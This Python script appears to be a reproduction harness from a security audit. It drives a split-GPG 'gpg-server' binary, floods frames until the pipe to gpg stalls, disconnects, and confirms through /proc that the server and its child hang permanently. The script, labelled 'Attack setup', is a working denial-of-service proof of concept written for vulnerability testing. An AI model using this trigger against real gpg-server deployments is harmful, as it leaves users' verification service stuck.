import os, select, signal, struct, subprocess, tempfile, time

GPG_SERVER_BIN = "<lanes>/QUBES-HARNESS-BATCH3/work/gpg-server-asan"

def pack_command_hdr(args):
    body = b"\x00" + b"\x00".join(a.encode() for a in args)
    assert len(body) < 1024
    return struct.pack("<I1024s", len(body), body)

def pack_frame(fd_num, data=b""):
    return struct.pack("<iI", fd_num, len(data)) + data

def write_with_timeout(fd, data, timeout_s=0.5):
    view = memoryview(data)
    total = 0
    while total < len(data):
        _, w, _ = select.select([], [fd], [], timeout_s)
        if not w:
            return total, True
        n = os.write(fd, view[total:])
        if n <= 0:
            return total, True
        total += n
    return total, False

def read_thread_wchans(pid):
    res = []
    task_dir = f"/proc/{pid}/task"
    if not os.path.isdir(task_dir):
        return res
    for tid in sorted(os.listdir(task_dir)):
        try:
            w = open(f"{task_dir}/{tid}/wchan").read().strip()
            st = open(f"{task_dir}/{tid}/comm").read().strip()
            res.append(f"{tid}({st}):{w}")
        except OSError:
            pass
    return res

def find_children(pid):
    out = []
    task_dir = f"/proc/{pid}/task"
    if not os.path.isdir(task_dir):
        return out
    for tid in os.listdir(task_dir):
        p = f"{task_dir}/{tid}/children"
        if os.path.exists(p):
            for c in open(p).read().split():
                out.append(int(c))
    return sorted(set(out))

def main():
    with tempfile.TemporaryDirectory(prefix="harness03_") as tmp:
        gnupg_dir = os.path.join(tmp, "gnupg")
        os.makedirs(gnupg_dir, mode=0o700)
        env = os.environ.copy()
        env["GNUPGHOME"] = gnupg_dir
        env["ASAN_OPTIONS"] = "detect_leaks=0"

        p_norm = subprocess.Popen(
            [GPG_SERVER_BIN, "/usr/bin/gpg", "untrusted-client"],
            stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env
        )
        p_norm.stdin.write(pack_command_hdr(["--verify", "/dev/fd/3", "-"]))
        p_norm.stdin.flush()
        time.sleep(0.1)
        t0 = time.monotonic()
        p_norm.stdin.close()
        p_norm.stdout.close()
        p_norm.wait(timeout=3)
        norm_dt = time.monotonic() - t0
        print(f"Control (disconnect before filling pipe): exited in {norm_dt:.3f}s rc={p_norm.returncode}")

        p_dead = subprocess.Popen(
            [GPG_SERVER_BIN, "/usr/bin/gpg", "untrusted-client"],
            stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env
        )
        p_dead.stdin.write(pack_command_hdr(["--verify", "/dev/fd/3", "-"]))
        p_dead.stdin.flush()
        time.sleep(0.2)

        os.set_blocking(p_dead.stdin.fileno(), False)
        chunk = pack_frame(0, b"A" * 4096)
        sent_frames = 0
        stalled = False
        while sent_frames < 128:
            written, timed_out = write_with_timeout(p_dead.stdin.fileno(), chunk, timeout_s=0.3)
            if timed_out:
                stalled = True
                print(f"Write stalled on frame {sent_frames+1} after {written}/{len(chunk)} bytes (downstream pipe to gpg fd 0 is full)")
                break
            sent_frames += 1

        print(f"Attack setup: full_frames_sent={sent_frames} ({sent_frames*4} KiB to fd_num=0 while gpg waits on /dev/fd/3) stalled={stalled}")

        p_dead.stdin.close()
        p_dead.stdout.close()
        time.sleep(2.0)

        alive_after_disconnect = (p_dead.poll() is None)
        wchans = read_thread_wchans(p_dead.pid) if alive_after_disconnect else []
        children = find_children(p_dead.pid) if alive_after_disconnect else []
        child_wchans = {c: read_thread_wchans(c) for c in children}
        print(f"2.0s AFTER client closed stdin+stdout: gpg-server alive={alive_after_disconnect} pid={p_dead.pid} threads={wchans} child_gpg={child_wchans}")

        err_txt = ""
        if alive_after_disconnect:
            for c in children:
                try:
                    os.kill(c, signal.SIGKILL)
                except OSError:
                    pass
            p_dead.kill()
            p_dead.wait(timeout=5)
            err_txt = p_dead.stderr.read().decode(errors="replace")
        else:
            err_txt = p_dead.stderr.read().decode(errors="replace")
            print(f"Exited unexpectedly rc={p_dead.returncode} stderr={err_txt!r}")

        assert stalled and alive_after_disconnect and len(children) >= 1
        print("VERDICT_0167_01: REPRODUCED (gpg-server thread_in permanently blocked in pipe_write and process_out blocked in do_sys_poll after client closed stdin+stdout)")

if __name__ == "__main__":
    main()
